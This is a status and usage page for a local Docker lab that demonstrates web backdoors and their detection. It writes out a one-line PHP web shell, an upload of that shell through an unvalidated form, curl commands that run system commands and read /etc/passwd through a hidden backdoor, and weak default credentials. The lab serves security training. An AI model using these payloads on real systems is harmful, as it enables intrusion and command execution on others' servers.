# Backdoor Demo - Currently Running

## ✅ Status: ALL SYSTEMS OPERATIONAL

### 🌐 Access URLs

| Component | URL | Credentials |
|-----------|-----|-------------|
| **Victim Web App** | http://localhost:8080 | N/A |
| **Monitoring Dashboard** | http://localhost:9090 | N/A |
| **Admin Panel** | http://localhost:8080/admin.php | admin/admin123 |
| **Hidden Backdoor** | http://localhost:8080/.backdoor.php?cmd=whoami | N/A |

### 🐳 Running Containers

```bash
docker ps --filter "name=backdoor"
```

- `backdoor-victim` - Port 8080 (Web Application)
- `backdoor-attacker` - No exposed ports (Attack Tools)
- `backdoor-monitoring` - Port 9090 (Dashboard)

### 🔴 Quick Attack Examples

#### 1. Web Shell Commands
```bash
# Execute whoami
curl "http://localhost:8080/.backdoor.php?cmd=whoami"

# List files
curl "http://localhost:8080/.backdoor.php?cmd=ls+-la"

# Read /etc/passwd
curl "http://localhost:8080/.backdoor.php?cmd=cat+/etc/passwd"

# Check system info
curl "http://localhost:8080/.backdoor.php?cmd=uname+-a"
```

#### 2. File Upload Attack
```bash
# Create malicious PHP file
echo '<?php system($_GET["c"]); ?>' > evil.php

# Upload via web interface
# Visit: http://localhost:8080
# Or use curl:
curl -F "fileToUpload=@evil.php" http://localhost:8080/upload.php

# Execute uploaded file
curl "http://localhost:8080/uploads/evil.php?c=whoami"
```

#### 3. Admin Panel Access
```bash
# Login credentials
Username: admin
Password: admin123

# Alternative accounts
root/root
backdoor/secret
```

#### 4. Interactive Attacker Console
```bash
# Access attacker container
docker exec -it backdoor-attacker /bin/bash

# Navigate to attacks
cd /attacks

# Run interactive menu
./menu.sh

# Or run specific attacks
./exploits/01_webshell_attack.sh
./exploits/03_file_upload.sh
./exploits/04_bruteforce.sh
```

### 🛡️ Detection Scripts

```bash
# Scan for web shells
docker exec backdoor-victim bash /detection/scan_webshell.sh /var/www/html

# Network analysis
docker exec backdoor-victim bash /detection/network_analysis.sh

# File integrity check
docker exec backdoor-victim bash /detection/integrity_check.sh

# Persistence check
docker exec backdoor-victim bash /detection/persistence_scan.sh
```

### 📊 Monitoring & Logs

```bash
# View victim logs (real-time)
docker logs -f backdoor-victim

# View attacker logs
docker logs -f backdoor-attacker

# View monitoring logs
docker logs -f backdoor-monitoring

# View all logs
docker-compose logs -f
```

### 🔍 Exploring the System

#### Victim Container
```bash
# Access victim shell
docker exec -it backdoor-victim /bin/bash

# List backdoors
ls -la /var/www/html/

# Check Apache logs
tail -f /var/log/apache2/access.log
tail -f /var/log/apache2/error.log
```

#### Attacker Container
```bash
# Access attacker shell
docker exec -it backdoor-attacker /bin/bash

# List available exploits
ls -la /attacks/exploits/

# View payloads
cat /attacks/payloads/reverse_shells.txt
```

### 🎯 Complete Attack Scenarios

#### Scenario 1: Web Shell Discovery and Exploitation
```bash
# 1. Discover hidden backdoor
curl -I http://localhost:8080/.backdoor.php

# 2. Execute commands
curl "http://localhost:8080/.backdoor.php?cmd=whoami"

# 3. Enumerate system
curl "http://localhost:8080/.backdoor.php?cmd=uname+-a"

# 4. List sensitive files
curl "http://localhost:8080/.backdoor.php?cmd=cat+/etc/passwd"
```

#### Scenario 2: File Upload to Shell Execution
```bash
# 1. Create PHP backdoor
echo '<?php system($_GET["x"]); ?>' > backdoor.php

# 2. Upload through web interface
open http://localhost:8080

# 3. Execute commands
curl "http://localhost:8080/uploads/backdoor.php?x=id"
```

#### Scenario 3: Admin Panel Compromise
```bash
# 1. Attempt login
curl -d "username=admin&password=admin123" \
     -c cookies.txt \
     http://localhost:8080/admin.php

# 2. Execute commands via admin panel
curl -b cookies.txt \
     -d "command=whoami&execute=1" \
     http://localhost:8080/admin.php
```

### 🧪 Testing Detection

```bash
# Run all detection scripts in sequence
docker exec backdoor-victim bash -c '
  echo "=== Web Shell Scan ==="
  bash /detection/scan_webshell.sh /var/www/html
  echo ""
  echo "=== Network Analysis ==="
  bash /detection/network_analysis.sh
  echo ""
  echo "=== Persistence Check ==="
  bash /detection/persistence_scan.sh
'
```

### 📸 Current System State

**Backdoors Planted:**
- ✅ `.backdoor.php` - Hidden web shell
- ✅ `admin.php` - Weak authentication panel
- ✅ `reverse-shell-trigger.php` - Reverse shell capability
- ✅ `upload.php` - No file validation
- ✅ `test_shell.php` - Uploaded during demo (in /uploads/)

**Attack Scripts Available:**
1. `01_webshell_attack.sh` - Web shell exploitation
2. `02_reverse_shell.sh` - Reverse shell attack
3. `03_file_upload.sh` - File upload bypass
4. `04_bruteforce.sh` - Admin panel bruteforce
5. `05_persistence.sh` - Persistence mechanisms
6. `06_exfiltration.sh` - Data exfiltration
7. `07_privesc_check.sh` - Privilege escalation check

### 🧹 Management Commands

```bash
# Check container status
docker-compose ps

# Restart specific container
docker-compose restart victim-app

# View resource usage
docker stats backdoor-victim backdoor-attacker backdoor-monitoring

# Stop all containers
docker-compose stop

# Start all containers
docker-compose start

# Remove everything
docker-compose down

# Remove with volumes
docker-compose down -v

# Full cleanup (including images)
docker-compose down -v --rmi all
```

### 🔐 Security Notes

⚠️ **IMPORTANT:** This is an isolated educational environment with intentional vulnerabilities.

- **Network:** Isolated Docker network (172.25.0.0/16)
- **Exposure:** Only ports 8080 and 9090 exposed to host
- **Purpose:** Educational security training only
- **Warning:** NEVER use these techniques on unauthorized systems

### 📚 Documentation Files

- `README.md` - Complete overview
- `QUICKSTART.md` - Quick start guide
- `SECURITY_GUIDE.md` - Detailed security analysis
- `USAGE_EXAMPLES.md` - Step-by-step examples
- `diagrams/ARCHITECTURE.md` - System architecture
- `RUNNING_DEMO.md` - This file (current status)

### 🎓 Learning Path

1. **Beginner:** Explore web app → Try web shell → View logs
2. **Intermediate:** Upload files → Run attack scripts → Use detection tools
3. **Advanced:** Chain attacks → Analyze traffic → Develop countermeasures

---

**Demo Created:** October 9, 2025  
**All systems operational and ready for security training!**

